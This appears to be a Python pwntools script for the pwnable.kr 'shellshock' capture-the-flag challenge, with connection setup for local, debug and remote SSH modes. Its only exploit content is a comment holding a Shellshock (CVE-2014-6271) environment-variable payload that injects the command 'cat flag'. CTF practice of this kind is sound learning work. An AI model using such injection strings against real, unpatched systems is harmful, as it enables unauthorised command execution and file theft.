import argparse
from pwn import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './shellshock'
elf = ELF(PROG)
libc = elf.libc
gdb_script = ''

def start():
    if args.r:
        _ssh = ssh(PROG[2:], 'pwnable.kr', 2222, 'guest')
        return _ssh
    elif args.d:
        return gdb.debug(PROG, gdb_script)
    else:
        return process(PROG)

### ------------------ EXPLOIT ------------------ ###

# env var='() { ignore this;}; cat flag' ./shellshock
# only if I knew CVE-2014-6271 ten years ago..!!

